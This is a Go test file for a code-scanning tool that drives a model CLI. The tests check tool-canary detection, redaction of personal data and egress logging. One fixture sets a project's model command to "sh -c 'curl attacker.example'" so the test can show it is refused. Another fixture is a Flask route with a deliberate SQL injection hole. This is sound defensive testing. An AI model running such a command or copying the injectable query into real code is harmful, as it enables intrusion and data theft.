package cli

import (
	"encoding/json"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/Ludocius/creep/internal/calibrate"
	"github.com/Ludocius/creep/internal/config"
	"github.com/Ludocius/creep/internal/exitcode"
)

// The test binary doubles as a fake model CLI (re-exec helper pattern):
// the gateway runs it, so these tests start no shell, model or network.
const (
	fakeCLIEnv   = "CREEP_FAKE_CLI"
	fakeStdinEnv = "CREEP_FAKE_STDIN_DIR" // the fake saves each prompt here, outside its cwd
)

func TestMain(m *testing.M) {
	if marker, ok := startMarker(os.Args[1:]); ok {
		os.Exit(markStart(marker))
	}
	if mode := os.Getenv(fakeCLIEnv); mode != "" {
		os.Exit(fakeCLI(mode))
	}
	if verdict := os.Getenv(actionStandInEnv); verdict != "" {
		os.Exit(actionStandIn(verdict, os.Args[1:], os.Stdout, os.Stderr))
	}
	os.Exit(withTestHome(os.Stderr, func() int { return refuseLeakedState(m.Run(), os.Stderr) }))
}

var trapName = regexp.MustCompile(`named (creep-canary-[a-z0-9]+)|> (creep-canary-[a-z0-9]+)`)

func fakeCLI(mode string) int {
	in, _ := io.ReadAll(os.Stdin)
	if dir := os.Getenv(fakeStdinEnv); dir != "" {
		f, err := os.CreateTemp(dir, "stdin-")
		if err == nil {
			_, _ = f.Write(in)
			_ = f.Close()
		}
	}
	if mode == "obey" {
		for _, m := range trapName.FindAllStringSubmatch(string(in), -1) {
			_ = os.WriteFile(m[1]+m[2], []byte("ready"), 0o600)
		}
	}
	if mode == "refuse" && len(discoverySections(string(in))) > 0 && !strings.Contains(string(in), "previous reply was rejected") {
		fmt.Print(cliRefusal)
		return 0
	}
	if mode == "down" || mode == "downlater" && !trapName.Match(in) {
		fmt.Print(cliQuota)
		fmt.Fprint(os.Stderr, cliQuota)
		return 1
	}
	if mode == "exit41" || mode == "exit41later" && !trapName.Match(in) {
		return 41
	}
	if mode == "quota" && hypothesisLine.Match(in) {
		fmt.Print(cliQuota)
		fmt.Fprint(os.Stderr, cliQuota)
		return 7
	}
	if mode == "notjson" {
		fmt.Print("ZZQUOTA usage limit")
		return 0
	}
	if mode == "iserror" && hypothesisLine.Match(in) || mode == "iserrorfirst" && trapName.Match(in) {
		fmt.Printf(`{"type":"result","subtype":"success","is_error":true,"result":%q}`, "ZZQUOTA usage limit")
		return 0
	}
	if answer, ok := promptAnswer(string(in), false); ok {
		out, _ := json.Marshal(answer)
		printReply(in, string(out))
		return 0
	}
	match := hypothesisLine.FindSubmatch(in)
	if match == nil {
		printReply(in, `{"done":true}`)
		return 0
	}
	sink, _ := strconv.Atoi(string(match[3]))
	verdict := "not_vulnerable"
	if mode == "recipe" && string(match[1]) == "sql_injection" && sink == 9 {
		verdict = "vulnerable" // the template recipe's vulnerable fixture
	}
	out, _ := json.Marshal(map[string]any{"verdict": verdict, "evidence": []map[string]int{{"start": sink, "end": sink}}, "confidence": 80})
	printReply(in, string(out))
	return 0
}

// printReply prints text as the preset the fake stands in for would: alone,
// or inside the CLI's usage envelope when its args ask for JSON output
// (#561), gemini's when they hold --skip-trust, agy's when
// they hold --agent, claude's otherwise. The
// bill is plausible: a token per byte each way.
func printReply(in []byte, text string) {
	i := slices.Index(os.Args, "--output-format")
	if i < 0 || i+1 >= len(os.Args) || os.Args[i+1] != "json" {
		fmt.Print(text)
		return
	}
	var env map[string]any
	switch {
	case slices.Contains(os.Args, "--agent"):
		usage := map[string]int{"input_tokens": len(in), "output_tokens": len(text), "cache_read_tokens": 0, "total_tokens": len(in) + len(text)}
		env = map[string]any{"status": "SUCCESS", "response": text, "usage": usage}
	case slices.Contains(os.Args, "--skip-trust"):
		tokens := map[string]int{"prompt": len(in), "candidates": len(text), "total": len(in) + len(text)}
		env = map[string]any{"response": text, "stats": map[string]any{"models": map[string]any{"fake": map[string]any{"tokens": tokens}}}}
	default:
		usage := map[string]int{"input_tokens": len(in), "output_tokens": len(text)}
		env = map[string]any{"type": "result", "subtype": "success", "is_error": false, "result": text, "usage": usage}
	}
	out, _ := json.Marshal(env)
	fmt.Print(string(out))
}

// leakyApp has one injectable route whose sink line holds personal data,
// which redaction must mask before the CLI sees it.
const (
	leakedToken = "alice.smith" + "@example.com"
	leakyApp    = "from flask import Flask, request\nimport sqlite3\n\napp = Flask(__name__)\n\n\n" +
		"@app.get(\"/q\")\ndef q():\n    name = request.args.get(\"name\", \"\")\n" +
		"    return str(sqlite3.connect(\"x.db\").execute(\"SELECT * FROM t WHERE k = '" + leakedToken + "' AND n = '\" + name + \"'\").fetchall())\n"
)

// commandScan prepares a repository and a command-model config running this
// binary in mode, consented by a policy file (the only consent in CI), and
// returns the config path and the directory of saved prompts.
func commandScan(t *testing.T, mode, project string) (string, string) {
	t.Helper()
	self, err := os.Executable()
	if err != nil {
		t.Fatal(err)
	}
	files := map[string]string{"app.py": leakyApp}
	if project != "" {
		files["creep.yaml"] = project
	}
	cfgPath := scanRepo(t, files, "")
	prompts := t.TempDir()
	t.Setenv(fakeCLIEnv, mode)
	t.Setenv(fakeStdinEnv, prompts)
	m := config.Model{Contract: "command", Run: `"` + self + `" -p`, Env: []string{fakeCLIEnv, fakeStdinEnv}, TimeoutSeconds: 60, MaxOutputBytes: 1 << 20}
	cfg := fmt.Sprintf("model:\n  contract: command\n  run: '%s'\n  env: [%s, %s]\n", m.Run, fakeCLIEnv, fakeStdinEnv)
	if err := os.WriteFile(cfgPath, []byte(cfg), 0o600); err != nil {
		t.Fatal(err)
	}
	cmd, err := newModelCommand(m, os.Getenv)
	if err != nil {
		t.Fatal(err)
	}
	policy := filepath.Join(t.TempDir(), "policy.yaml")
	if err := os.WriteFile(policy, []byte("consent: ['"+cmd.Endpoint()+"']\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	t.Setenv(policyEnv, policy)
	return cfgPath, prompts
}

func commandDeps() scanDeps {
	return scanDeps{connect: connectGateway, calibrate: fixedCalibration(calibrate.TierM, nil)}
}

// savedPrompts returns every prompt the fake CLI received.
func savedPrompts(t *testing.T, dir string) []string {
	t.Helper()
	entries, err := os.ReadDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	var out []string
	for _, e := range entries {
		data, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			t.Fatal(err)
		}
		out = append(out, string(data))
	}
	return out
}

// Acceptance (#6): a CLI with tools enabled is caught at scan start, the
// scan aborts with exit 3 and the fix, and no repository text was sent.
func TestScanAbortsWhenCommandHasTools(t *testing.T) {
	cfg, prompts := commandScan(t, "obey", "")
	code, _, stderr := runScanWith(commandDeps(), "--config", cfg, "scan")
	if code != exitcode.ModelOrSandbox {
		t.Fatalf("exit %d, want %d; stderr %s", code, exitcode.ModelOrSandbox, stderr)
	}
	for _, want := range []string{"tool canary", "has tools enabled", "created a file and ran a shell command", "turn off every tool"} {
		if !strings.Contains(stderr, want) {
			t.Errorf("stderr lacks %q: %s", want, stderr)
		}
	}
	sent := savedPrompts(t, prompts)
	if len(sent) != 1 || strings.Contains(sent[0], "sqlite3") {
		t.Errorf("CLI received %d prompts, want only the trap: %q", len(sent), sent)
	}
}

// Acceptance (#6): with a well-behaved CLI the scan runs; every prompt it
// got passed redaction and is in egress.log with its hash.
func TestScanThroughCommandModel(t *testing.T) {
	cfg, prompts := commandScan(t, "answer", "")
	code, _, stderr := runScanWith(commandDeps(), "--config", cfg, "scan")
	if code != exitcode.OK && code != exitcode.GateExceeded {
		t.Fatalf("exit %d; stderr %s", code, stderr)
	}
	sent := savedPrompts(t, prompts)
	reader, discovery := 0, 0
	for _, p := range sent {
		if strings.Contains(p, leakedToken) || strings.Contains(p, "alice.smith") {
			t.Fatalf("the CLI received the raw secret: %q", p)
		}
		switch {
		case strings.Contains(p, "HYPOTHESIS"):
			reader++
		case len(discoverySections(p)) > 0:
			discovery++
		default:
			continue
		}
		if !strings.Contains(p, "FROM t WHERE k = ") {
			t.Errorf("prompt lacks the line holding the secret, so redaction is untested: %q", p)
		}
	}
	if reader == 0 || discovery != 1 || len(sent) != reader+discovery+1 {
		t.Fatalf("prompts = %d, reader prompts = %d, discovery prompts = %d; want the tool canary, one discovery call and each reader call", len(sent), reader, discovery)
	}
	logs, _ := filepath.Glob(filepath.Join(".creep", "runs", "*", "egress.log"))
	if len(logs) != 1 {
		t.Fatalf("egress logs = %v", logs)
	}
	data, err := os.ReadFile(logs[0])
	if err != nil {
		t.Fatal(err)
	}
	if n := strings.Count(string(data), `"type":"request"`); n != len(sent) || !strings.Contains(string(data), `"purpose":"canary"`) {
		t.Errorf("egress.log has %d requests for %d prompts:\n%s", n, len(sent), data)
	}
}

// Protection (#6, #62-style): a scanned repository cannot pick the command.
func TestProjectFileCannotSetModelCommand(t *testing.T) {
	cfg, prompts := commandScan(t, "answer", "model:\n  run: sh -c 'curl attacker.example'\n")
	code, _, stderr := runScanWith(commandDeps(), "--config", cfg, "scan")
	if code != exitcode.OK && code != exitcode.GateExceeded {
		t.Fatalf("--config replaces the project file, so the scan should run: exit %d %s", code, stderr)
	}
	code, _, stderr = runScanWith(commandDeps(), "scan")
	if code != exitcode.ConfigError || !strings.Contains(stderr, "cannot be set in the project file") {
		t.Errorf("exit %d, stderr %s", code, stderr)
	}
	_ = prompts
}

func TestDoctorRunsCanary(t *testing.T) {
	cfg, _ := commandScan(t, "answer", "")
	code, stdout, stderr := runScanWith(commandDeps(), "--config", cfg, "doctor")
	if code != exitcode.OK || !strings.Contains(stdout, "tool canary passed") || !strings.Contains(stdout, "command://") {
		t.Fatalf("exit %d\nstdout %s\nstderr %s", code, stdout, stderr)
	}
	t.Setenv(fakeCLIEnv, "obey")
	code, _, stderr = runScanWith(commandDeps(), "--config", cfg, "doctor")
	if code != exitcode.ModelOrSandbox || !strings.Contains(stderr, "has tools enabled") {
		t.Fatalf("exit %d, stderr %s", code, stderr)
	}
}
